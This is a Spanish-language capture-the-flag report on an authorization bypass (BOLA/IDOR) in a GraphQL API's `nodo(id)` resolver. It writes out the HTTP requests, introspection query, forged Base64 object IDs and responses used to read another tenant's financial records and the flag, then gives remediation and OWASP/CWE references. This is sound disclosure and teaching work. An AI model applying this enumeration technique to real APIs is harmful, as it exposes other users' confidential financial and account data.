# Reto 65 · API · «Cuentas claras: Red Achiote» (46 pts) — Reporte #297

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 65 / 69 (API, 46 pts)
- **Reporte:** #297 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 06:47:43 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** El reporte se aceptó.

---
# Control de acceso roto (BOLA/IDOR) en el resolvedor GraphQL `nodo(id)` de Red Achiote

**Flag:** `VDP{lote8_a15_st0jvsh8qenwu2}`

## Resumen

La API GraphQL de Red Achiote (`POST https://a90830c82683.vpd.do/graphql`) presenta una vulnerabilidad de **Broken Object Level Authorization (BOLA / IDOR)** en el campo de consulta `nodo(id: ID)`. Aunque las consultas habituales `liquidacion(numero: Int)` y `entrega(numero: Int)` validan correctamente que el registro pertenezca a la huerta del usuario autenticado, el resolvedor alternativo `nodo(id: ID)` (estilo Relay Global Object Identification) decodifica el identificador Base64 (`<Tipo>:<numero>`) y devuelve directamente el objeto `Liquidacion` o `Entrega` sin verificar la propiedad de la huerta.

Con la llave de Mireya Tovar (huerta **La Colorada**, `achiote-colorada-mireya-2026`), es posible consultar liquidaciones y entregas de cualquier otra huerta de la red —por ejemplo, la liquidación `1045` de la huerta **El Bijao**— exponiendo precio por kilo, neto a pagar, cuenta bancaria/de pago y el sello de auditoría `VDP{lote8_a15_st0jvsh8qenwu2}`.

---

## Pasos para reproducir

### 1. Identificar la huerta autenticada y sus propios registros

Consultar la identidad de la cuenta (`yo`) y sus liquidaciones (`liquidaciones`) enviando la petición `POST /graphql` con el token de Mireya Tovar:

```http
POST /graphql HTTP/1.1
Host: a90830c82683.vpd.do
Authorization: Bearer achiote-colorada-mireya-2026
Content-Type: application/json

{"query":"{ yo { nombre huerta { id nombre vereda } } liquidaciones { id numero mes neto sello } }"}
```

Respuesta:

```json
{
  "data": {
    "yo": {
      "nombre": "Mireya Tovar",
      "huerta": {
        "id": "SHVlcnRhOjQ=",
        "nombre": "La Colorada",
        "vereda": "Alto del Viento"
      }
    },
    "liquidaciones": [
      {
        "id": "TGlxdWlkYWNpb246MTA0Ng==",
        "numero": 1046,
        "mes": "2026-11",
        "neto": 2911000,
        "sello": null
      },
      {
        "id": "TGlxdWlkYWNpb246MTA0MA==",
        "numero": 1040,
        "mes": "2026-10",
        "neto": 2229000,
        "sello": null
      }
    ]
  }
}
```

Al decodificar los valores de `id` en Base64 se observa el patrón `<Tipo>:<numero>`:

- `TGlxdWlkYWNpb246MTA0Ng==` -> `Liquidacion:1046`
- `TGlxdWlkYWNpb246MTA0MA==` -> `Liquidacion:1040`

### 2. Descubrir la ruta alternativa mediante introspección GraphQL

Solicitar el esquema completo mediante `__schema` en `POST /graphql`:

```json
{"query":"{ __schema { queryType { fields { name args { name type { name kind ofType { name kind } } } } } } }"}
```

Entre los campos disponibles en `Consulta` aparecen:

- `liquidacion(numero: Int) -> Liquidacion`
- `entrega(numero: Int) -> Entrega`
- `nodo(id: ID) -> Nodo` (interfaz implementada por `Huerta`, `Entrega` y `Liquidacion`)

### 3. Comprobar el comportamiento autorizado (contraste) con `liquidacion(numero)`

Intentar consultar la liquidación `1045` mediante la consulta estándar `liquidacion(numero: 1045)`:

```json
{"query":"{ liquidacion(numero: 1045) { id numero mes neto sello } }"}
```

Respuesta (el control de acceso bloquea correctamente la consulta):

```json
{
  "data": {
    "liquidacion": null
  },
  "errors": [
    {
      "message": "Su huerta no tiene una liquidación con el número 1045.",
      "locations": [{ "line": 1, "column": 3 }],
      "path": ["liquidacion"],
      "extensions": { "codigo": "NO_ENCONTRADA" }
    }
  ]
}
```

De forma análoga, `entrega(numero: 525)` devuelve `"Su huerta no tiene una entrega con el número 525."` (`NO_ENCONTRADA`).

### 4. Evadir el control de autorización usando `nodo(id)`

Codificar en Base64 el identificador global de la liquidación `1045` (`Liquidacion:1045` -> `TGlxdWlkYWNpb246MTA0NQ==`) y consultarlo a través de `nodo(id: ID)` usando un fragmento en línea (`... on Liquidacion`):

```http
POST /graphql HTTP/1.1
Host: a90830c82683.vpd.do
Authorization: Bearer achiote-colorada-mireya-2026
Content-Type: application/json

{"query":"{ nodo(id: \"TGlxdWlkYWNpb246MTA0NQ==\") { id ... on Liquidacion { numero mes kilos precioKilo anticipo neto cuentaPago estado huerta { id nombre vereda } sello } } }"}
```

Respuesta:

```json
{
  "data": {
    "nodo": {
      "id": "TGlxdWlkYWNpb246MTA0NQ==",
      "numero": 1045,
      "mes": "2026-11",
      "kilos": 875,
      "precioKilo": 9600,
      "anticipo": 2000000,
      "neto": 6400000,
      "cuentaPago": "BIJ-0071-3390",
      "estado": "POR_PAGAR",
      "huerta": {
        "id": "SHVlcnRhOjE=",
        "nombre": "El Bijao",
        "vereda": "Quebrada Honda"
      },
      "sello": "VDP{lote8_a15_st0jvsh8qenwu2}"
    }
  }
}
```

El mismo fallo afecta a los objetos `Entrega`: al consultar `nodo(id: "RW50cmVnYTo1MjU=")` (`Entrega:525`), la API devuelve la entrega de la huerta **Buenavista** (`230` kg, `2026-11-17`, humedad `8.3`), a pesar de que `entrega(numero: 525)` la deniega.

---

## Impacto

- **Exposición total de información comercial y financiera confidencial:** cualquier usuario con una llave de API válida puede leer las liquidaciones (`kilos`, `precioKilo`, `anticipo`, `neto`, `cuentaPago`, `estado`, `sello`) y entregas de todas las demás huertas de Red Achiote (`El Bijao`, `Las Tinajas`, `Buenavista`, `San Isidro`, `Mata de Guadua`), rompiendo la promesa de aislamiento entre huertas y explicando cómo terceros conocían el monto exacto a pagar en noviembre a otra huerta.
- **Alcance y repetibilidad:** los identificadores globales son deterministas y secuenciales (`Liquidacion:1041`..`1048`, `Entrega:525`, etc.) codificados únicamente en Base64 (no cifrados ni firmados), lo que permite enumerar sistemáticamente todos los registros históricos y actuales de la red.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Validar la pertenencia a la huerta en el resolvedor `nodo(id)` y en la capa de acceso a datos:**
  - Centralizar la verificación de autorización (`registro.huerta_id == usuario_autenticado.huerta_id`) en la función/servicio de repositorio que recupera `Liquidacion` y `Entrega`, de modo que **todos** los resolvedores (`liquidacion`, `entrega` y `nodo`) apliquen exactamente la misma regla de negocio.
  - Si el objeto solicitado por `nodo(id)` no pertenece a la huerta del usuario autenticado, devolver `null` (o el mismo error `NO_ENCONTRADA` / `NO_AUTORIZADA`) sin filtrar su existencia ni sus campos.

### Controles adicionales de defensa en profundidad

1. **Usar identificadores opacos no predecibles:** reemplazar los números secuenciales en los IDs globales por UUIDs v4 o identificadores aleatorios de alta entropía para impedir la enumeración trivial de registros.
2. **Restringir la introspección GraphQL en producción:** deshabilitar `__schema` / `__type` en entornos productivos si no es estrictamente necesaria para clientes externos, reduciendo el descubrimiento automático de rutas alternativas.
3. **Monitoreo y auditoría:** registrar intentos de consulta sobre objetos ajenos a la huerta del token autenticado para detectar enumeración o abuso.

---

## Referencias

- **OWASP API Security Top 10 (2023):** API1:2023 — *Broken Object Level Authorization*
- **CWE-639:** *Authorization Bypass Through User-Controlled Key*
- **CWE-284:** *Improper Access Control*
